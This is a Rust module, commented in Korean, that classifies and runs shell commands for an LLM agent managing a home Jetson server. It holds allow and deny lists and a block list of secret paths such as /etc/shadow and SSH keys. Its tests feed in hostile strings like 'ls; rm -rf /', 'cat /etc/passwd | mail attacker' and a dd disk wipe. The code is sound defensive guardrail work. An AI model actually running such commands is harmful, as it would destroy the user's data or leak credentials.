//! 집 컴퓨터(젯슨) 자체를 다루는 도구.
//!
//! HOS를 "IoT 리모컨"이 아니라 **집의 운영체제**로 만드는 부분이다. 에이전트가
//! 조명만 켜고 끄는 게 아니라 디스크를 살펴보고, 서비스 상태를 보고, 필요하면
//! 파일을 정리할 수 있어야 한다.
//!
//! # 안전 설계
//!
//! LLM에게 셸을 주는 일이라 가드레일이 핵심이다. 세 겹으로 막는다.
//!
//! 1. **셸을 거치지 않는다.** 명령을 문자열이 아니라 `argv` 배열로 받아
//!    `Command::new(argv[0]).args(&argv[1..])`로 실행한다. `sh -c`를 쓰지 않으므로
//!    `;`, `&&`, `|`, `$(...)`, 백틱 같은 체이닝이 **문법적으로 불가능**하다.
//!    모델이 `"rm -rf / ; echo done"`을 넣어도 그건 프로그램 이름 하나일 뿐이다.
//!
//! 2. **읽기만 즉시 실행한다.** 상태를 바꾸지 않는 명령은 바로 돌리고,
//!    나머지는 전부 사용자 수락을 받는다(능동 제안과 같은 구조).
//!
//! 3. **비밀은 아예 못 읽는다.** settings.json에는 LLM API 키가, users.json에는
//!    비밀번호 해시가, sessions.json에는 로그인 토큰이, tls-key.pem에는 개인키가
//!    들어 있다. `cat`은 읽기 전용이지만
//!    이것들을 읽으면 그 내용이 **LLM 컨텍스트로 들어가고 화면에도 찍힌다**.
//!    읽기 명령이라도 이 경로들은 거부한다.

use std::collections::HashSet;
use std::process::Stdio;

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use tokio::sync::Mutex;

/// 명령 하나가 돌 수 있는 최대 시간. 넘으면 죽인다.
const COMMAND_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(20);

/// LLM에게 돌려줄 출력의 최대 길이. 긴 로그를 통째로 넣으면 컨텍스트가 날아간다.
const MAX_OUTPUT_CHARS: usize = 4000;

/// 상태를 바꾸지 않는 프로그램. 이 목록에 있으면 수락 없이 바로 실행한다.
///
/// 보수적으로 고른다. 애매하면 넣지 않는다 — 빠뜨려서 수락을 한 번 더 받는 건
/// 불편할 뿐이지만, 잘못 넣으면 사용자 모르게 시스템이 바뀐다.
const READ_ONLY_PROGRAMS: &[&str] = &[
    "ls", "cat", "head", "tail", "wc", "stat", "file", "realpath", "basename", "dirname",
    "df", "du", "free", "uptime", "date", "uname", "hostname", "whoami", "id", "which",
    "ps", "pgrep", "printenv", "lsblk", "lsusb", "lscpu", "ip", "ss",
    "journalctl", "dmesg", "nvidia-smi", "tegrastats", "vcgencmd", "sensors",
    "grep", "egrep", "fgrep", "sort", "uniq", "cut", "diff", "md5sum", "sha256sum",
];

// 아래는 "조회 도구처럼 보이지만 다른 프로그램을 실행할 수 있어" 일부러 뺐다.
// 목록에 넣었다면 수락 없이 임의 명령이 실행됐을 것이다:
//   env  : `env FOO=1 rm -rf /` 처럼 뒤에 오는 프로그램을 그대로 실행한다
//   awk  : `awk 'BEGIN{system("...")}'` 로 셸을 부른다
//   sed  : GNU sed의 `s///e` 플래그가 치환 결과를 명령으로 실행한다
//   top  : 대화형에서 명령 실행이 가능하다
// 조회 용도는 printenv / grep / cut / head 로 충분하다.

/// 수락을 받아도 절대 실행하지 않는 프로그램.
///
/// 시연 도중 젯슨이 복구 불가능해지는 것만 막는다. 목록이 짧은 이유는,
/// 나머지는 전부 사용자 수락을 거치기 때문이다.
const DENIED_PROGRAMS: &[&str] = &[
    "mkfs", "mkfs.ext4", "mkfs.vfat", "fdisk", "parted", "sgdisk", "wipefs",
    "dd", "shred", "passwd", "useradd", "userdel", "usermod", "visudo",
    "init", "halt", "poweroff",
];

/// 읽기 명령이라도 건드리면 안 되는 경로 조각.
///
/// 전부 "읽는 순간 비밀이 LLM 컨텍스트와 화면으로 새는" 것들이다.
const SECRET_PATH_MARKERS: &[&str] = &[
    "settings.json",   // LLM API 키
    "users.json",      // argon2 비밀번호 해시
    "sessions.json",   // 로그인 토큰 — 한 줄이면 비밀번호 없이 들어온다
    "tls-key.pem",     // TLS 개인키
    "/etc/shadow",
    "/etc/gshadow",
    "/etc/sudoers",
    "id_rsa",
    "id_ed25519",
    "id_ecdsa",
    ".aws/credentials",
    "authorized_keys",
];

/// `find`/`xargs`처럼 읽기 도구인 척하면서 무엇이든 실행할 수 있는 인자.
const ESCAPE_HATCH_ARGS: &[&str] = &["-exec", "-execdir", "-delete", "-ok", "-okdir", "-fprint"];

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Classification {
    /// 바로 실행해도 되는 조회 명령.
    ReadOnly,
    /// 실행 전에 사용자 수락이 필요하다. 문자열은 왜 필요한지에 대한 설명.
    NeedsApproval(String),
    /// 수락을 받아도 실행하지 않는다.
    Denied(String),
}

/// argv를 보고 바로 실행할지, 수락을 받을지, 거부할지 정한다.
pub fn classify(argv: &[String]) -> Classification {
    let Some(program_path) = argv.first() else {
        return Classification::Denied("실행할 명령이 비어 있습니다.".into());
    };

    // 경로로 주든 이름으로 주든 같은 프로그램으로 본다(/bin/rm 과 rm).
    let program = program_path.rsplit('/').next().unwrap_or(program_path).to_string();

    if program.is_empty() {
        return Classification::Denied("실행할 명령이 비어 있습니다.".into());
    }
    if DENIED_PROGRAMS.contains(&program.as_str()) {
        return Classification::Denied(format!(
            "'{program}'은(는) 되돌릴 수 없는 작업이라 HOS에서 실행하지 않습니다."
        ));
    }

    // 비밀이 담긴 파일은 읽기 명령이라도 막는다. 읽는 순간 LLM 컨텍스트로 들어간다.
    for arg in argv.iter().skip(1) {
        let lowered = arg.to_lowercase();
        if let Some(marker) = SECRET_PATH_MARKERS.iter().find(|m| lowered.contains(&m.to_lowercase())) {
            return Classification::Denied(format!(
                "'{marker}'에는 비밀 정보(키·비밀번호)가 들어 있어 열람할 수 없습니다."
            ));
        }
    }

    let is_read_only_program = READ_ONLY_PROGRAMS.contains(&program.as_str());

    // 읽기 도구인 척하면서 임의 명령을 실행하는 인자가 섞이면 읽기로 보지 않는다.
    if is_read_only_program {
        if let Some(bad) = argv.iter().skip(1).find(|a| ESCAPE_HATCH_ARGS.contains(&a.as_str())) {
            return Classification::NeedsApproval(format!(
                "'{bad}' 옵션은 다른 명령을 실행할 수 있어 확인이 필요합니다."
            ));
        }
    }

    // systemctl은 하위 명령에 따라 성격이 완전히 다르다.
    if program == "systemctl" {
        const SYSTEMCTL_READ: &[&str] =
            &["status", "is-active", "is-enabled", "is-failed", "list-units", "list-unit-files", "show", "cat"];
        let sub = argv.iter().skip(1).find(|a| !a.starts_with('-'));
        return match sub.map(|s| s.as_str()) {
            Some(s) if SYSTEMCTL_READ.contains(&s) => Classification::ReadOnly,
            Some(s) => Classification::NeedsApproval(format!("서비스를 '{s}' 합니다.")),
            None => Classification::ReadOnly,
        };
    }

    if is_read_only_program {
        Classification::ReadOnly
    } else {
        Classification::NeedsApproval(format!("'{program}'은(는) 시스템을 변경할 수 있습니다."))
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CommandOutcome {
    pub argv: Vec<String>,
    pub exit_code: Option<i32>,
    pub stdout: String,
    pub stderr: String,
    pub truncated: bool,
}

fn clamp(text: &str) -> (String, bool) {
    if text.chars().count() <= MAX_OUTPUT_CHARS {
        return (text.to_string(), false);
    }
    (text.chars().take(MAX_OUTPUT_CHARS).collect(), true)
}

/// 실제로 명령을 돌린다. **셸을 거치지 않는다** — 이게 이 모듈의 핵심 안전장치다.
pub async fn execute(argv: &[String]) -> Result<CommandOutcome, String> {
    let Some(program) = argv.first() else {
        return Err("실행할 명령이 비어 있습니다.".into());
    };

    let mut cmd = tokio::process::Command::new(program);
    cmd.args(&argv[1..])
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        // 자식이 손자를 남기더라도 그룹째 정리할 수 있게 한다.
        .process_group(0)
        .kill_on_drop(true);

    let child = cmd.output();
    let out = match tokio::time::timeout(COMMAND_TIMEOUT, child).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => return Err(format!("'{program}' 실행에 실패했습니다: {e}")),
        Err(_) => {
            return Err(format!(
                "'{program}'이(가) {}초 안에 끝나지 않아 중단했습니다.",
                COMMAND_TIMEOUT.as_secs()
            ))
        }
    };

    let (stdout, t1) = clamp(&String::from_utf8_lossy(&out.stdout));
    let (stderr, t2) = clamp(&String::from_utf8_lossy(&out.stderr));
    Ok(CommandOutcome {
        argv: argv.to_vec(),
        exit_code: out.status.code(),
        stdout,
        stderr,
        truncated: t1 || t2,
    })
}

// ===================== 수락 대기 명령 =====================

/// 사용자 수락을 기다리는 명령.
#[derive(Debug, Clone, Serialize)]
pub struct PendingCommand {
    pub id: String,
    pub argv: Vec<String>,
    /// 왜 수락이 필요한지 (사용자에게 보여줄 문장).
    pub reason: String,
    /// 에이전트가 밝힌 목적.
    pub purpose: String,
    pub created_at: String,
}

#[derive(Default)]
pub struct PendingCommands {
    current: Mutex<Option<PendingCommand>>,
}

impl PendingCommands {
    pub async fn set(&self, c: PendingCommand) {
        *self.current.lock().await = Some(c);
    }
    pub async fn get(&self) -> Option<PendingCommand> {
        self.current.lock().await.clone()
    }
    /// 꺼내면서 비운다. 수락/거절 양쪽 다 한 번만 처리되게 한다.
    pub async fn take(&self) -> Option<PendingCommand> {
        self.current.lock().await.take()
    }
}

pub fn new_pending(argv: Vec<String>, reason: String, purpose: String) -> PendingCommand {
    PendingCommand {
        id: uuid::Uuid::new_v4().simple().to_string()[..8].to_string(),
        argv,
        reason,
        purpose,
        created_at: crate::logbuf::local_hms(),
    }
}

/// 결과를 LLM에게 돌려줄 형태로 만든다.
pub fn outcome_to_value(o: &CommandOutcome) -> Value {
    json!({
        "success": o.exit_code == Some(0),
        "exit_code": o.exit_code,
        "stdout": o.stdout,
        "stderr": o.stderr,
        "truncated": o.truncated,
    })
}

/// 사용자에게 보여줄 한 줄짜리 명령 표기.
pub fn render(argv: &[String]) -> String {
    argv.iter()
        .map(|a| if a.contains(' ') { format!("\"{a}\"") } else { a.clone() })
        .collect::<Vec<_>>()
        .join(" ")
}

/// 중복 없이 허용 프로그램 목록을 보여준다(도구 설명용).
pub fn read_only_list() -> String {
    let set: HashSet<&&str> = READ_ONLY_PROGRAMS.iter().collect();
    let mut v: Vec<&str> = set.into_iter().copied().collect();
    v.sort_unstable();
    v.join(", ")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn argv(s: &[&str]) -> Vec<String> {
        s.iter().map(|x| x.to_string()).collect()
    }

    #[test]
    fn read_only_commands_run_immediately() {
        for c in [
            vec!["df", "-h"],
            vec!["ps", "aux"],
            vec!["uptime"],
            vec!["ls", "/home/kimtaehun"],
            vec!["systemctl", "status", "hos-core"],
            vec!["journalctl", "-u", "hos-core", "-n", "50"],
        ] {
            assert_eq!(classify(&argv(&c)), Classification::ReadOnly, "{c:?}");
        }
    }

    #[test]
    fn mutating_commands_need_approval() {
        for c in [
            vec!["rm", "/tmp/x"],
            vec!["mv", "a", "b"],
            vec!["mkdir", "/tmp/new"],
            vec!["systemctl", "restart", "hos-core"],
            vec!["apt", "install", "htop"],
            vec!["reboot"],
        ] {
            assert!(
                matches!(classify(&argv(&c)), Classification::NeedsApproval(_)),
                "{c:?} 가 수락 없이 통과함"
            );
        }
    }

    /// 모델이 셸 문자열을 통째로 넣으면 그건 "그런 이름의 프로그램"이 되어
    /// 허용 목록에 없으므로 즉시 실행되지 않는다.
    ///
    /// (`["ls","&&","rm","-rf","/"]`처럼 쪼개서 넣는 경우는 ReadOnly가 맞다 —
    /// 셸을 거치지 않으므로 ls가 `&&`라는 이름의 파일을 찾을 뿐 아무 일도 없다.
    /// 실행이 체이닝되지 않는다는 건 `executes_without_a_shell`이 증명한다.)
    #[test]
    fn shell_strings_are_not_read_only() {
        for c in [
            vec!["ls; rm -rf /"],
            vec!["df && reboot"],
            vec!["cat /etc/passwd | mail attacker"],
            vec!["$(reboot)"],
        ] {
            assert_ne!(classify(&argv(&c)), Classification::ReadOnly, "{c:?}");
        }
    }

    /// 조회 도구인 척하면서 임의 프로그램을 실행할 수 있는 것들이
    /// 허용 목록에 들어가면, 수락 없이 무엇이든 돌아간다.
    #[test]
    fn programs_that_can_launch_other_programs_are_not_read_only() {
        for c in [
            vec!["env", "FOO=1", "rm", "-rf", "/tmp/x"],
            vec!["awk", "BEGIN{system(\"rm -rf /\")}"],
            vec!["sed", "s/a/b/e", "/tmp/f"],
            vec!["top"],
        ] {
            assert_ne!(classify(&argv(&c)), Classification::ReadOnly, "{c:?} 가 즉시 실행됨");
        }
    }

    /// 이게 이 모듈에서 가장 중요한 테스트다. settings.json에는 LLM API 키가 들어 있어
    /// 읽는 순간 LLM 컨텍스트와 화면에 그대로 찍힌다.
    #[test]
    fn secrets_are_never_readable_even_with_read_only_tools() {
        for c in [
            vec!["cat", "/home/kimtaehun/hos_core/settings.json"],
            vec!["cat", "settings.json"],
            vec!["head", "-5", "users.json"],
            vec!["cat", "/home/kimtaehun/hos_core/tls-key.pem"],
            vec!["cat", "/etc/shadow"],
            vec!["cat", "/home/kimtaehun/.ssh/id_ed25519"],
            vec!["grep", "key", "/home/kimtaehun/hos_core/settings.json"],
        ] {
            assert!(
                matches!(classify(&argv(&c)), Classification::Denied(_)),
                "{c:?} 로 비밀을 읽을 수 있음"
            );
        }
    }

    #[test]
    fn catastrophic_programs_are_denied_outright() {
        for c in [vec!["mkfs.ext4", "/dev/sda1"], vec!["dd", "if=/dev/zero", "of=/dev/sda"], vec!["passwd", "root"]] {
            assert!(matches!(classify(&argv(&c)), Classification::Denied(_)), "{c:?}");
        }
    }

    /// find는 읽기 도구지만 -exec 로 무엇이든 실행할 수 있다.
    #[test]
    fn read_only_tools_with_escape_hatches_need_approval() {
        for c in [
            vec!["find", "/tmp", "-name", "*.log", "-delete"],
            vec!["find", "/", "-exec", "rm", "{}", ";"],
        ] {
            assert!(
                matches!(classify(&argv(&c)), Classification::NeedsApproval(_)),
                "{c:?} 가 즉시 실행으로 분류됨"
            );
        }
    }

    /// /bin/rm 처럼 경로로 줘도 같은 판정이어야 한다.
    #[test]
    fn full_paths_resolve_to_the_same_program() {
        assert_eq!(classify(&argv(&["/bin/ls"])), Classification::ReadOnly);
        assert!(matches!(classify(&argv(&["/bin/rm", "-rf", "/tmp/x"])), Classification::NeedsApproval(_)));
        assert!(matches!(classify(&argv(&["/sbin/mkfs.ext4", "/dev/sda"])), Classification::Denied(_)));
    }

    #[test]
    fn empty_input_is_rejected() {
        assert!(matches!(classify(&[]), Classification::Denied(_)));
        assert!(matches!(classify(&argv(&[""])), Classification::Denied(_)));
    }

    #[tokio::test]
    async fn executes_without_a_shell() {
        // 셸을 거쳤다면 두 번째 인자가 별도 명령으로 실행됐을 것이다.
        // 거치지 않으므로 echo 가 그대로 문자열로 출력한다.
        let out = execute(&argv(&["echo", "hello; whoami"])).await.expect("실행 실패");
        assert_eq!(out.exit_code, Some(0));
        assert!(out.stdout.contains("hello; whoami"), "stdout={}", out.stdout);
    }

    #[tokio::test]
    async fn missing_program_reports_an_error_instead_of_panicking() {
        let r = execute(&argv(&["definitely-not-a-real-program-xyz"])).await;
        assert!(r.is_err());
    }

    #[tokio::test]
    async fn pending_command_is_taken_only_once() {
        let p = PendingCommands::default();
        p.set(new_pending(argv(&["rm", "/tmp/x"]), "변경".into(), "정리".into())).await;
        assert!(p.get().await.is_some());
        assert!(p.take().await.is_some());
        assert!(p.take().await.is_none(), "두 번 수락되면 안 된다");
    }

    #[test]
    fn render_quotes_arguments_with_spaces() {
        assert_eq!(render(&argv(&["ls", "/home/my dir"])), "ls \"/home/my dir\"");
    }
}
